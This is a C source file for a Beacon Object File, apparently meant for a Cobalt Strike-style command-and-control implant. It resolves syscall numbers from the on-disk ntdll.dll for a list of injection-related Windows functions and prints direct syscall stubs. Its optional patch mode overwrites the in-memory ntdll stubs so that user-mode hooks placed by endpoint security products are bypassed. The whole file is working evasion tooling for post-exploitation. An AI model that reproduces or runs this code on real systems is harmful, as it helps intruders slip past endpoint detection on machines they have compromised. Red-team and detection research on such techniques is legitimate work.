/*
 * bof-syscallstub [functions] [patch]
 *
 * Resolve syscall numbers from the clean on-disk ntdll and print the direct
 * syscall stub for each function:
 *
 *   4c 8b d1            mov r10, rcx
 *   b8 <ssn> 00 00      mov eax, <ssn>
 *   0f 05               syscall
 *   c3                  ret
 *
 * Pass patch=1 to overwrite the in-memory stub with that sequence, which
 * bypasses user-mode hooks without depending on a full clean-section restore.
 * Only the current process is touched.
 *
 * Cannot resolve functions that are not real syscalls (e.g. NtCurrentTeb).
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "pehelp.h"

static const char *default_funcs =
    "NtCreateFile,NtOpenProcess,NtReadVirtualMemory,NtWriteVirtualMemory,"
    "NtAllocateVirtualMemory,NtProtectVirtualMemory,NtCreateThreadEx,"
    "NtQueueApcThread,NtMapViewOfSection,NtUnmapViewOfSection,"
    "NtQuerySystemInformation,NtQueryInformationProcess,"
    "NtSetInformationThread,NtCreateUserProcess,NtOpenProcessToken,"
    "NtAdjustPrivilegesToken,NtDuplicateObject,NtClose,NtDelayExecution,"
    "NtWaitForSingleObject";

static int next_name(const char **pp, char *out, int cap)
{
    const char *p = *pp;
    int n = 0;

    while (*p == ' ' || *p == ',' || *p == '\t') p++;
    if (!*p) return 0;
    while (*p && *p != ',' && *p != ' ' && *p != '\t' && n < cap - 1)
        out[n++] = *p++;
    out[n] = 0;
    *pp = p;
    return n > 0;
}

void go(char *args, int alen)
{
    datap parser;
    char *list = NULL;
    int llen = 0, do_patch = 0;
    char path[MAX_PATH];
    unsigned char *file = NULL;
    unsigned int fsize = 0;
    bof_pe pe;
    HMODULE mod;
    unsigned char *base;
    const char *p;
    char name[128];
    int found = 0, unknown = 0, patched = 0, failed = 0;

    BeaconDataParse(&parser, args, alen);
    list = BeaconDataExtract(&parser, &llen);
    do_patch = BeaconDataInt(&parser);
    if (!list || !list[0]) list = (char *)default_funcs;

    if (!KERNEL32$GetSystemDirectoryA(path, sizeof(path))) {
        bof_error_win32("GetSystemDirectory", KERNEL32$GetLastError(),
                        "cannot locate the system directory");
        return;
    }
    bof_strncat(path, "\\ntdll.dll", sizeof(path) - bof_strlen(path) - 1);

    if (bof_read_file(path, &file, &fsize) != 0) {
        bof_error_win32("read ntdll.dll", KERNEL32$GetLastError(),
                        "the clean DLL is not readable");
        bof_error_context("path", path);
        return;
    }
    if (bof_pe_init(&pe, file, fsize) != 0) {
        bof_error_text("parse ntdll.dll", "not a valid PE32+ image");
        KERNEL32$VirtualFree(file, 0, MEM_RELEASE);
        return;
    }

    mod = KERNEL32$GetModuleHandleA("ntdll.dll");
    if (!mod) {
        bof_error_win32("GetModuleHandle(ntdll.dll)", KERNEL32$GetLastError(),
                        "ntdll is not loaded in this process");
        KERNEL32$VirtualFree(file, 0, MEM_RELEASE);
        return;
    }
    base = (unsigned char *)mod;

    BeaconPrintf(CALLBACK_OUTPUT, "================ Direct syscall stubs ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "  %-32s %-6s %s\n", "FUNCTION", "SSN", "STUB");

    p = list;
    while (next_name(&p, name, sizeof(name))) {
        DWORD rva = 0;
        unsigned char bytes[32];
        int ssn;
        int i;

        if (bof_pe_export_rva(&pe, name, &rva) != 0 ||
            bof_pe_export_bytes(&pe, name, bytes, sizeof(bytes)) != 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "  %-32s %-6s <not exported>\n", name, "-");
            unknown++;
            continue;
        }
        ssn = bof_pe_stub_ssn(bytes, sizeof(bytes));
        if (ssn < 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "  %-32s %-6s <not a syscall stub>\n",
                         name, "-");
            unknown++;
            continue;
        }

        BeaconPrintf(CALLBACK_OUTPUT,
                     "  %-32s 0x%03x 4c8bd1b8%02x%02x00000f05c3\n",
                     name, ssn, ssn & 0xff, (ssn >> 8) & 0xff);
        found++;

        if (do_patch) {
            unsigned char stub[16];
            unsigned char *target = base + rva;
            DWORD old = 0;

            for (i = 0; i < 11; i++) stub[i] = 0x90;
            stub[0] = 0x4c; stub[1] = 0x8b; stub[2] = 0xd1; stub[3] = 0xb8;
            stub[4] = (unsigned char)(ssn & 0xff);
            stub[5] = (unsigned char)((ssn >> 8) & 0xff);
            stub[6] = (unsigned char)((ssn >> 16) & 0xff);
            stub[7] = (unsigned char)((ssn >> 24) & 0xff);
            stub[8] = 0x0f; stub[9] = 0x05; stub[10] = 0xc3;

            if (!KERNEL32$VirtualProtect(target, 11,
                                         PAGE_EXECUTE_READWRITE, &old)) {
                bof_error_win32("VirtualProtect", KERNEL32$GetLastError(),
                                "cannot make the stub writable");
                bof_error_context("function", name);
                failed++;
                continue;
            }
            bof_memcpy(target, stub, 11);
            KERNEL32$VirtualProtect(target, 11, old, &old);
            KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(), target, 11);
            patched++;
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "\n[*] %d stub(s) resolved, %d unresolved", found, unknown);
    if (do_patch)
        BeaconPrintf(CALLBACK_OUTPUT, ", %d patched, %d failed", patched, failed);
    BeaconPrintf(CALLBACK_OUTPUT, "\n");
    if (!do_patch)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] rerun with patch=1 to write the stubs into this process\n");

    KERNEL32$VirtualFree(file, 0, MEM_RELEASE);
}
